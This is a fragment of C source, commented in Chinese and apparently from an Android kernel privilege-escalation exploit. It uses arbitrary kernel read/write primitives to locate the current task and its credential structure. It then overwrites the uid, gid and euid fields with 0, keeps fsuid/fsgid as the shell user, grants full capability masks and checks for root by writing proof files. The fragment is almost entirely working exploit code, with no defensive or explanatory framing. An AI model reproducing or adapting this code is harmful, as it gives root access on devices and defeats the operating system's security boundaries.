        /* ---------- 阶段 6 v10：pid=0 + cred uid/gid/euid…=0, 但 fsuid/fsgid=2000（保持对 shell 文件的 DAC 访问） ---------- */
        int uid0 = 0;
        {
          pin_to_core(0);
          uint64_t off0 = 0;
          noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0, taskp2 = 0;
          ssize_t o2 = noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          ssize_t o3 = noh_kread(hfd, (uintptr_t)eta, &taskp2, 8);
          if (!(o2 == 8 && taskp == taskp2 && taskp >= 0xffffffc000000000ULL)) return 27;
          uint64_t credp = 0;
          if (noh_kread(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &credp, 8) != 8 || credp < 0xffffffc000000000ULL) return 28;
          /* task->pid = 0 */
          uint32_t zero = 0;
          if (noh_kwrite(hfd, (uintptr_t)(taskp + 0x7b0), &zero, 4) != 4) return 29;
          /* cred: uid=gid=suid=sgid=euid=egid=0, fsuid=fsgid=2000 */
          uint32_t ids[8] = {0, 0, 0, 0, 0, 0, 2000, 2000};   /* uid,gid,suid,sgid,euid,egid,fsuid,fsgid */
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x04), ids, 32) != 32) return 31;
          uint64_t z64 = 0, full = 0x7fffffffffULL;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x28), &z64, 8) != 8) return 32;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x30), &full, 8) != 8) return 33;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x38), &full, 8) != 8) return 34;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x40), &full, 8) != 8) return 35;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x48), &z64, 8) != 8) return 36;
          uid_t u = getuid(); uid_t e = geteuid(); gid_t g = getgid(); gid_t ge = getegid();
          LOG("[*] v10: uid=%u euid=%u gid=%u egid=%u", (unsigned)u, (unsigned)e, (unsigned)g, (unsigned)ge);
          if (u == 0 && e == 0) {
            uid0 = 1;
            /* 1) 用 fsuid=2000 写 /data/local/tmp 文件 */
            int pf = open("/data/local/tmp/stage6_proof.txt", O_CREAT|O_WRONLY|O_TRUNC|O_CLOEXEC, 0644);
            int pfe = errno;
            if (pf >= 0) {
              const char *m = "uid0 fsuid2000 stage6 v10\n";
              ssize_t w = write(pf, m, strlen(m)); (void)w;
              close(pf);
            }
            struct stat st;
            int sret = stat("/data/local/tmp/stage6_proof.txt", &st);
            LOG("[*] v10: proof open=%d(e%d) stat=%d uid=%u", pf, pfe, sret, sret == 0 ? (unsigned)st.st_uid : 0u);
            /* 2) setresuid(0,0,0) 再试（此时 fsuid 也变 0）；先看它是否还 EPERM */
            errno = 0;
            long ru = syscall(SYS_setresuid, 0, 0, 0);
            int eu = errno;
            LOG("[*] v10: setresuid ret=%ld errno=%d -> uid=%u", ru, eu, (unsigned)getuid());
            if (ru != 0) {
              /* 恢复 fsuid=2000 以便继续写文件 */
              uint32_t f2000 = 2000;
              noh_kwrite(hfd, (uintptr_t)(credp + 0x1c), &f2000, 4);
              noh_kwrite(hfd, (uintptr_t)(credp + 0x20), &f2000, 4);
            }
            /* 3) 再写一个文件证明 fsuid 有效 */
            int pf2 = open("/data/local/tmp/stage6_proof2.txt", O_CREAT|O_WRONLY|O_TRUNC|O_CLOEXEC, 0644);
            if (pf2 >= 0) { ssize_t w = write(pf2, "ok\n", 3); (void)w; close(pf2); }
            LOG("[*] v10: proof2 open=%d errno=%d", pf2, errno);
            LOG("[+] v10: done");
            return 0;
          }
          return 175;
        }
